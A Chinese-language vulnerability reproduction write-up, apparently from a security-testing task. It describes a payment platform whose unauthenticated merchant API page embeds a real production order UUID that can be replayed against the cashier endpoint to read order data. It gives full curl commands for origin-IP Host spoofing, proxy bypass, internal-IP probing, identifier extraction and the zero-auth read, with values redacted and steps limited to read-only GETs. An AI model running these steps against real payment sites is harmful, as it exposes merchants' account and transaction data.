# 商户接入文档 /merchant-api.html 匿名可读 + 示例硬编码真实生产订单 → 零鉴权读单闭环

> 归属：task#237 / finding_id=3468（info-expose，medium）。真实订单标识、UTR、收款 VPA、
> 商户名均已脱敏为 `<REDACTED_*>`；复现时从目标文档里现取，不要抄本条的值。

## 一句话
支付平台把「商户接入说明」当静态页直接放在生产站点根目录，未鉴权任何人可读；
文档第 7.1 节「按 UTR 查询代收订单」的成功响应示例直接抄了一段**真实生产订单**，
泄露 `orderUuid`（UUIDv4，122 bit 不可枚举，实际充当 bearer 型订单凭据）、`orderNo`、
已提交 `utr`、收款 VPA、金额与状态。凭该 uuid 即可零鉴权调用收银台读回同一订单的真实数据。
**文档可读只是背景，真正的漏洞是「示例值能在业务接口上取回真实数据」这个闭环。**

## 前置条件
- 目标为 Indus/CEOpay 系 Java Spring 支付平台（`/public/brand`、`/app/usdt/config` 可作指纹），
  存在 `/merchant-api.html` 这类「商户接入 / API 文档」静态页。
- 零账号、零 Cookie、零 Authorization、零签名。
- 通道：`curl --noproxy '*'` 直连（走平台 mitm 或本机代理会 502/000/TLS EOF 或改写响应 = 全阴性假结论）；
  已知源站 IP 时自设 `Host` 最稳（该族 nginx 源站常不校验 Host），也可直接打 Cloudflare https 入口。
- 串行 ≥1.5s；全程只读 GET，**不要**拿文档里的 uuid 去发任何写请求（POST /utr 等）。

## 复现步骤

### 0) 通道校准（必做）
```bash
IP='<ORIGIN_IP>'; VH='web.<domain>'; UA='Mozilla/5.0 ... Chrome/131.0.0.0 Safari/537.36'
# 阴性对照：不存在的路径应回站点统一兜底页（记录其 status/size，用于区分真 404 与 SPA 回落）
curl -s --noproxy '*' -o /dev/null -w '%{http_code}|%{size_download}\n' \
  -H "Host: $VH" "http://$IP/__no_such_path_9911__"
```

### 1) 一发判活：文档是否匿名可读
```bash
curl -s --noproxy '*' -m 10 -A "$UA" -H "Host: $VH" -o doc.html \
  -w '%{http_code}|%{size_download}\n' "http://$IP/merchant-api.html"
# 命中示例：200|41366
```
判据落在 **status + 固定字节数 + 正文关键词**三件套，不能只看 200（SPA/兜底页也会 200）。

### 2) Host 矩阵 + 公网入口：排除「单机遗留文件」
```bash
for h in web.<domain> www.<domain> api.<domain> <domain>; do
  curl -s --noproxy '*' -m 10 -H "Host: $h" -o /dev/null \
    -w "$h -> %{http_code}|%{size_download}\n" "http://$IP/merchant-api.html"
done
curl -s --noproxy '*' -m 15 -o /dev/null -w 'cf -> %{http_code}|%{size_download}\n' \
  "https://$VH/merchant-api.html"
curl -s --noproxy '*' -m 10 -o int_doc.html -w 'intranet -> %{http_code}|%{size_download}\n' \
  "http://<INTERNAL_IP>/merchant-api.html"
```
四个 Host + Cloudflare 入口 + 内网同源实例全部返回同一 status/size、正文逐字节一致
⇒ 文档面对外全域可读且无环境隔离，不是某台机器上的调试残留。

### 3) 关键动作：从文档里提取示例真实订单标识
```bash
grep -oE '"orderUuid"[[:space:]]*:[[:space:]]*"[0-9a-f-]{36}"' doc.html | sort -u
grep -oE '"orderNo"[[:space:]]*:[[:space:]]*"[A-Za-z0-9]+"'   doc.html | sort -u
grep -oE '"utr"[[:space:]]*:[[:space:]]*"[0-9]+"'             doc.html | sort -u
# 定位小节：搜 "按 UTR 查询" 或 "GET /v1.2/order/utr/" 找到第 7.1 节示例响应
grep -n -B3 -A8 'v1.2/order/utr' doc.html | sed -e 's/<[^>]*>//g'
```
要区分两种示例：
- **脱敏造数**：`00000000-0000-0000-0000-000000000000`、`your-order-uuid`、`xxx` → 不是漏洞；
- **真实订单**：合法 UUIDv4（第 13 位为 4、第 17 位 ∈ 8/9/a/b）、19 位左右真实 orderNo、
  9–12 位纯数字 UTR、`xxx@bank` 形态 VPA → 进入第 4 步闭环。

### 4) 闭环判定：拿 uuid 去收银台零鉴权读单
```bash
UUID='<从文档提取的 orderUuid>'
curl -s --noproxy '*' -m 10 -A "$UA" -H "Host: $VH" \
  -w '\n[http=%{http_code} %{size_download}B]\n' "http://$IP/cashier/$UUID"
```
命中回显（字段名固定，顺序可能不同）：
```json
{"code":200,"message":"success","data":{
  "orderUuid":"<同一 uuid>","orderNo":"<REDACTED_ORDER_NO>",
  "utr":"<REDACTED_UTR>","merchantName":"<REDACTED_MERCHANT>",
  "amount":10000,"currency":"INR","upiId":"<REDACTED_VPA>",
  "payeeAccount":"<REDACTED_VPA>","showQrcode":1,"showUtr":1,
  "status":"S","expireAt":"...","createdAt":"..."}}
```
**只有这一步成功，才把「文档可读」升级为「生产订单数据泄露」。**
配套读面：`GET /cashier/{uuid}/status`（状态轮询），同一 uuid 长期可复用（订单是历史单）。

### 5) 顺带记录该文档给出的后续契约（只读，不消耗写权限）
- `GET /v1.2/order/utr/{utr}` —— 按 UTR 反查订单（文档第 7.1 节标题即此接口）；
- GraphQL `orderRetrieve` —— 按 uuid / code / externalId / 状态 / 时间检索订单；
- 文档同时暴露内部实例地址形态与 `/v1.2` 全量接口清单，可直接当后续商户面验证的契约。
- 文档里的示例签名凭据（`x-guarder-id` 形如 `TEST0001` + `test-secret` 形态）通常是脱敏值，
  实测该示例商户在本实例返回 `4001 Merchant not found` ⇒ **不要浪费时间用它建单**。

## 判据（三条缺一不可）
1. 匿名请求文档返回 200，且多个 Host / 公网入口 / 内网实例返回同一 status + 同一字节数；
2. 文档正文中能 grep 出符合真实格式的 `orderUuid` / `orderNo` / `utr`（非占位符）；
3. 用该 uuid 打 `/cashier/{uuid}` 返回 `code=200` 且 `data` 含金额、收款 VPA、UTR、状态
   —— 证明示例值就是生产数据。

## 影响
- 泄露 `orderUuid`：UUIDv4 122 bit 空间，**不可枚举**，等同于该订单的 bearer 凭据；
  持有者可反复匿名读取该商户的收款账户（VPA）、订单金额、已提交 UTR 与支付状态。
- 该文档往往是同类平台「收银台免鉴权读单面」的**唯一已知 uuid 来源**：接口本身能读，
  但没有 uuid 就等于打不动；文档把可枚举性为零的标识白送出来，两个独立缺陷被串成一条可用链。
- 文档同时暴露商户 API 全量契约（按 UTR 反查、GraphQL 检索），为后续商户面验证提供入口清单。
- 不涉及写操作即造成资金/商户敏感数据可读，定级 medium；若同文档还含可用商户密钥则升 high。

## 证伪条件（写结论前必须排除）
- 文档在源站需要认证（401/403 或登录跳转）；
- 示例 uuid 已换成脱敏值，`/cashier/{uuid}` 返回 404 或 `code!=200`；
- 仅某一个 Host 可读、其余 404 —— 更像单 vhost 遗留文件，影响面要降级；
- 200 但正文是 SPA 兜底页 / 统一 404 页（比对第 0 步基线的字节数与 sha256 即可识别）。

## 失败时的常见原因
1. **没加 `--noproxy '*'`**：走平台 mitm 或本机代理 → 000 / 502 / TLS EOF / 响应被改写，
   最容易把可读判成不可读。有 CDN 时用 `--resolve <host>:443:<origin_ip>` 钉源站。
2. **只打 Cloudflare 入口**：CF 可能缓存/改写/拦截，且部分源站特性在 CF 后不可见 → 源站直连复核。
3. **把 SPA 兜底页当命中**：`/merchant-api.html` 不存在时前端路由仍回 200 大页面，
   必须比对字节数与正文关键词（`orderUuid`、`v1.2/order/utr`）。
4. **grep 到的是占位符就下结论**：`your-uuid` / 全 0 UUID 无价值，必须格式校验 + 闭环第 4 步。
5. **拿文档 uuid 去发写请求**：会真实改动生产订单，越过只读边界；本类测试只做 GET。
6. **只测一个 Host 就收工**：多 Host 矩阵与内网实例能证明「文档面全域暴露」而非遗留文件。